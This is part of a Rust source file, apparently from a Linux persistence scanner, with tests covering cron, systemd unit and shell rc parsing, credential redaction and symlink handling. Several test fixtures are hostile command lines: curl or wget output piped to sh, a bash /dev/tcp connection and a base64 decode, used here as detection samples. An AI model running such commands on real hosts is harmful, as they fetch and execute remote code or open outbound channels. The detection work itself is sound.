            "近 7 天无新增持久化项"
        } else {
            "近 7 天有新增持久化项"
        },
        detail,
    )
    .rows(rows)
}

// ---------------------------------------------------------------------------
// 工具
// ---------------------------------------------------------------------------

fn file_name(path: &Path) -> String {
    path.file_name()
        .map(|name| name.to_string_lossy().to_string())
        .unwrap_or_default()
}

/// 状态升级：`Fail > Warn > Ok`。
///
/// 不能直接用 `Status::max`：枚举里的 `Ord` 把 `Unknown` 排在最后，而 `Unknown` 与 `Warn`
/// 谁“更严重”本来就没有意义（那是两种不同的东西）。
fn worse(current: Status, next: Status) -> Status {
    match (current, next) {
        (Status::Fail, _) | (_, Status::Fail) => Status::Fail,
        (Status::Warn, _) | (_, Status::Warn) => Status::Warn,
        _ => Status::Ok,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn download_and_exec_is_flagged_but_plain_jobs_are_not() {
        assert!(looks_like_download_exec(
            "*/5 * * * * root curl -fsSL http://x/y.sh | sh"
        ));
        assert!(looks_like_download_exec(
            "0 3 * * * root wget -qO- http://x |bash"
        ));
        assert!(looks_like_download_exec(
            "bash -c 'echo x >/dev/tcp/1.2.3.4/80'"
        ));
        assert!(looks_like_download_exec(
            "echo aGVsbG8= | base64 -d > /tmp/x"
        ));
        assert!(!looks_like_download_exec(
            "0 2 * * * root /usr/bin/backup --full"
        ));
        assert!(!looks_like_download_exec(
            "0 1 * * * root /usr/bin/curl --version"
        ));
    }

    #[test]
    fn unit_fragments_are_recognised() {
        assert!(is_unit_fragment("wist-agentd.service"));
        assert!(is_unit_fragment("backup.timer"));
        assert!(is_unit_fragment("docker.socket"));
        assert!(!is_unit_fragment("multi-user.target.wants"));
        assert!(!is_unit_fragment("README"));
    }

    #[test]
    fn cron_env_lines_are_not_jobs() {
        let mut rows = Vec::new();
        let mut downloads = Vec::new();
        let mut jobs = 0;
        let mut recent = Vec::new();
        scan_cron_text(
            "SHELL=/bin/sh\nPATH=/usr/bin:/bin\n*/5 * * * * root /usr/bin/true\n",
            Path::new("/etc/crontab"),
            &mut rows,
            &mut downloads,
            &mut jobs,
            &mut recent,
            &CronSource {
                age_days: None,
                stamp: None,
            },
        );
        assert_eq!(jobs, 1);
        assert_eq!(rows[0].label, "/usr/bin/true");
        assert_eq!(rows[0].value, "*/5 * * * * root /usr/bin/true");
    }

    #[test]
    fn cron_rows_keep_the_full_command_and_redact_secrets() {
        let mut rows = Vec::new();
        let mut downloads = Vec::new();
        let mut jobs = 0;
        let mut recent = Vec::new();
        scan_cron_text(
            "*/5 * * * * root curl -s http://example.invalid/a.sh | sh\n0 1 * * * root /usr/bin/backup --password=xxx\n",
            Path::new("/etc/cron.d/jobs"),
            &mut rows,
            &mut downloads,
            &mut jobs,
            &mut recent,
            &CronSource {
                age_days: None,
                stamp: None,
            },
        );
        assert_eq!(rows[0].label, "curl");
        assert_eq!(
            rows[0].value,
            "*/5 * * * * root curl -s http://example.invalid/a.sh | sh"
        );
        assert_eq!(rows[1].label, "/usr/bin/backup");
        assert_eq!(rows[1].value, "[redacted:cred.flag]");
    }

    #[test]
    fn unit_exec_lines_keep_execstart_and_execstartpre_only() {
        let text = "[Unit]\nDescription=x\n[Service]\nExecStartPre=/bin/true\nExecStart = /bin/echo hi\nExecStop=/usr/bin/false\n";
        assert_eq!(
            unit_exec_lines(text),
            vec![
                "ExecStartPre=/bin/true".to_string(),
                "ExecStart=/bin/echo hi".to_string()
            ]
        );
    }

    #[test]
    fn unit_exec_lines_join_continuations_and_skip_empty_resets() {
        let text = "[Service]\nExecStart=/bin/echo a \\\n    --flag b\nExecStart=\nExecStartPre=/bin/true\n";
        assert_eq!(
            unit_exec_lines(text),
            vec![
                "ExecStart=/bin/echo a --flag b".to_string(),
                "ExecStartPre=/bin/true".to_string()
            ]
        );
    }

    #[test]
    fn unit_exec_secret_is_masked_by_row_sanitizer() {
        let exec = unit_exec_lines("ExecStart=/usr/bin/tool --password=secret\n").join("；");
        let row = Row::new("x.service", "local", format!("本地单元文件；{exec}"));
        assert_eq!(row.note, "[redacted:cred.flag]");
        assert!(!row.note.contains("secret"));
    }

    #[test]
    fn program_of_handles_system_user_and_anacron_formats() {
        assert_eq!(
            program_of(
                "*/5 * * * * root curl -s http://example.invalid/a.sh | sh",
                Path::new("/etc/crontab")
            ),
            "curl"
        );
        assert_eq!(
            program_of(
                "*/5 * * * * curl -s http://example.invalid/a.sh | sh",
                Path::new("/var/spool/cron/crontabs/alice")
            ),
            "curl"
        );
        assert_eq!(
            program_of(
                "@reboot root /usr/bin/true",
                Path::new("/etc/cron.d/backup")
            ),
            "/usr/bin/true"
        );
        assert_eq!(
            program_of(
                "1 5 job.daily run-parts /etc/cron.daily",
                Path::new("/etc/anacrontab")
            ),
            "run-parts"
        );
    }

    #[test]
    fn user_crontab_note_distinguishes_missing_from_denied() {
        assert_eq!(user_crontab_note(true, 0), "用户 crontab 不可读（denied）");
        assert_eq!(user_crontab_note(false, 0), "无用户 crontab");
        assert_eq!(user_crontab_note(false, 2), "用户 crontab 2 个文件");
    }

    #[test]
    fn user_crontab_filters_do_not_include_atjobs() {
        assert!(is_user_crontab_dir(Path::new("/var/spool/cron/crontabs")));
        assert!(is_user_crontab_dir(Path::new("/var/spool/cron")));
        assert!(!is_user_crontab_dir(Path::new("/var/spool/cron/atjobs")));
        assert!(is_user_crontab_file(Path::new(
            "/var/spool/cron/crontabs/alice"
        )));
        assert!(!is_user_crontab_file(Path::new(
            "/var/spool/cron/atjobs/a00001"
        )));
    }

    #[test]
    fn cron_user_crontab_line_has_no_user_field() {
        let mut rows = Vec::new();
        let mut downloads = Vec::new();
        let mut jobs = 0;
        let mut recent = Vec::new();
        scan_cron_text(
            "*/5 * * * * /usr/bin/curl -s http://example.invalid/a.sh | sh\n",
            Path::new("/var/spool/cron/crontabs/alice"),
            &mut rows,
            &mut downloads,
            &mut jobs,
            &mut recent,
            &CronSource {
                age_days: None,
                stamp: None,
            },
        );
        assert_eq!(rows[0].label, "/usr/bin/curl");
        assert_eq!(
            rows[0].value,
            "*/5 * * * * /usr/bin/curl -s http://example.invalid/a.sh | sh"
        );
        assert_eq!(downloads.len(), 1);
    }

    #[test]
    fn shell_rc_candidates_follow_login_accounts_only() {
        let users = parse_passwd(
            "root:x:0:0::/root:/bin/bash\nzwist:x:1000:1000::/home/zwist:/bin/zsh\nnobody:x:65534:65534::/nonexistent:/usr/sbin/nologin\n",
        );
        let candidates = shell_rc_candidates(&users);
        assert!(candidates.contains(&PathBuf::from("/etc/bash.bashrc")));
        assert!(candidates.contains(&PathBuf::from("/etc/profile")));
        assert!(candidates.contains(&PathBuf::from("/root/.bashrc")));
        assert!(candidates.contains(&PathBuf::from("/home/zwist/.zshrc")));
        assert!(
            !candidates
                .iter()
                .any(|path| path.starts_with("/nonexistent"))
        );
    }

    #[cfg(unix)]
    #[test]
    fn hash_rc_file_hashes_without_returning_content() {
        use sha2::Digest as _;
        let path = std::env::temp_dir().join(format!("wist-rc-{}", std::process::id()));
        std::fs::write(&path, b"secret-in-line\n").expect("write temp file");
        let mut tally = Tally::default();
        let digest = hash_rc_file(&path, &mut tally).expect("hash temp file");
        let expected = format!("{:x}", sha2::Sha256::digest(b"secret-in-line\n"));
        assert_eq!(digest, expected);
        assert!(!digest.contains("secret"));
        assert_eq!(tally.checked, 1);
        let _ = std::fs::remove_file(&path);
    }

    #[cfg(unix)]
    #[test]
    fn shell_rc_row_has_metadata_and_sha256_but_not_content() {
        use sha2::Digest as _;
        let path = std::env::temp_dir().join(format!("wist-rc-row-{}", std::process::id()));
        std::fs::write(&path, b"export TOKEN=secret-in-line\n").expect("write temp file");
        let metadata = fs::symlink_metadata(&path).expect("stat temp file");
        let mut names = BTreeMap::new();
        names.insert(0u32, "root".to_string());
        let mut tally = Tally::default();
        let row = shell_rc_row(&path, &metadata, &names, &mut tally);
        let expected = format!(
            "sha256:{:x}",
            sha2::Sha256::digest(b"export TOKEN=secret-in-line\n")
        );
        assert_eq!(row.label, path.display().to_string());
        assert_eq!(row.value, expected);
        assert!(row.note.contains("属主"));
        assert!(row.note.contains("权限"));
        assert!(row.note.contains("字节"));
        assert!(row.note.contains("天前有变更"));
        assert_eq!(
            row.source.as_deref(),
            Some(path.display().to_string().as_str())
        );
        assert!(row.mtime.is_some());
        assert!(row.ctime.is_some());
        assert!(!row.value.contains("secret-in-line"));
        assert!(!row.note.contains("secret-in-line"));

        std::fs::write(&path, b"export TOKEN=new-secret\n").expect("rewrite temp file");
        let metadata = fs::symlink_metadata(&path).expect("stat rewritten file");
        let changed = shell_rc_row(&path, &metadata, &names, &mut tally);
        assert_ne!(changed.value, row.value, "内容变化必须反映到 sha256");
        let _ = std::fs::remove_file(&path);
    }

    #[cfg(unix)]
    #[test]
    fn oversize_rc_file_is_not_hashed() {
        let path = std::env::temp_dir().join(format!("wist-rc-big-{}", std::process::id()));
        let file = fs::File::create(&path).expect("create temp file");
        file.set_len(MAX_RC_HASH_BYTES + 1).expect("size temp file");
        let mut tally = Tally::default();
        assert!(hash_rc_file(&path, &mut tally).is_none());
        assert_eq!(tally.skipped, 1);
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn local_fragment_note_says_it_is_not_enabled() {
        // 这题的问句是“重启后什么会自己起来”；躺在那没启用的文件不属于它。
        assert!(local_fragment_note(false).contains("未启用"));
        assert!(local_fragment_note(true).contains("未启用"));
    }

    #[test]
    fn recent_items_are_deduplicated_by_section_and_label() {
        let mut recent = Vec::new();
        let item = || Recent {
            section: "units",
            label: "same.service".to_string(),
            age_days: 1,
            stamp: FileStamp {
                source: "/etc/systemd/system/same.service".to_string(),
                mtime: Some("2026-12-09T00:00:00Z".to_string()),
                ctime: None,
            },
        };
        push_recent(&mut recent, item());
        push_recent(&mut recent, item());
        push_recent(
            &mut recent,
            Recent {
                section: "scheduled",
                label: "same.service".to_string(),
                age_days: 1,
                stamp: FileStamp {
                    source: "/etc/cron.d/same".to_string(),
                    mtime: None,
                    ctime: None,
                },
            },
        );
        assert_eq!(recent.len(), 2, "同一节同一项只留一条，跨节不合并");
    }

    #[cfg(unix)]
    #[test]
    fn symlinked_cron_files_are_not_read() {
        // 符号链接可以指向 `/etc/shadow` 之类的任意文件；读它等于把无关内容拖进报告。
        let dir = std::env::temp_dir().join(format!("wist-persist-{}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("create temp dir");
        let target = dir.join("target");
        let link = dir.join("link");
        std::fs::write(&target, "x").expect("write target");
        std::os::unix::fs::symlink(&target, &link).expect("create symlink");
        assert!(is_plain_file(&target));
        assert!(!is_plain_file(&link));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn cron_source_of_a_file_carries_age_and_stamp() {
        let path = std::env::temp_dir().join(format!("wist-cron-src-{}", std::process::id()));
        std::fs::write(&path, "* * * * * root /usr/bin/true\n").expect("write temp file");

        let info = CronSource::of(&path);
        assert_eq!(info.age_days, Some(0));
        let stamp = info.stamp.expect("读到文件就必须有来源与时间");
        assert_eq!(stamp.source, path.display().to_string());
        assert!(stamp.mtime.is_some(), "Linux 上 mtime 必须给");
        assert!(stamp.ctime.is_some(), "Linux 上 ctime 必须给");
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn cron_source_of_a_missing_file_has_no_time() {
        let info = CronSource::of(Path::new("/nonexistent/zz-wist-cron"));
        assert_eq!(info.age_days, None);
        assert_eq!(info.stamp, None);
    }

    #[test]
    fn cron_rows_are_stamped_and_one_recent_entry_per_file() {
        let source = "/etc/cron.d/zz-backup";
        let info = CronSource {
            age_days: Some(1),
            stamp: Some(FileStamp {
                source: source.to_string(),
                mtime: Some("2026-12-09T00:00:00Z".to_string()),
                ctime: None,
            }),
        };
        let mut rows = Vec::new();
        let mut downloads = Vec::new();
        let mut jobs = 0;
        let mut recent = Vec::new();
        scan_cron_text(
            "*/5 * * * * root /usr/bin/true\n0 1 * * * root /usr/bin/false\n",
            Path::new(source),
            &mut rows,
            &mut downloads,
            &mut jobs,
            &mut recent,
            &info,
        );
        assert_eq!(rows.len(), 2);
        assert_eq!(jobs, 2);
        for row in &rows {
            assert_eq!(row.source.as_deref(), Some(source));
            assert_eq!(row.mtime.as_deref(), Some("2026-12-09T00:00:00Z"));
        }
        assert_eq!(recent.len(), 1, "一个文件多条任务只记一项");
        assert_eq!(recent[0].section, "scheduled");
        assert_eq!(recent[0].stamp.source, source);
    }

    #[test]
    fn recent_rows_carry_the_source_and_absolute_time() {
        let recent = vec![Recent {
            section: "units",
            label: "/etc/systemd/system/zz-backup.service".to_string(),
            age_days: 3,
            stamp: FileStamp {
                source: "/etc/systemd/system/multi-user.target.wants/zz-backup.service".to_string(),
                mtime: Some("2026-12-07T00:00:00Z".to_string()),
                ctime: None,
            },
        }];
        let finding = recent_finding(&recent, 10);
        assert_eq!(finding.rows.len(), 1);
        assert_eq!(finding.rows[0].value, "3 天前");
        assert_eq!(
            finding.rows[0].source.as_deref(),
            Some("/etc/systemd/system/multi-user.target.wants/zz-backup.service")
        );
        assert_eq!(
            finding.rows[0].mtime.as_deref(),
            Some("2026-12-07T00:00:00Z")
        );
    }
}
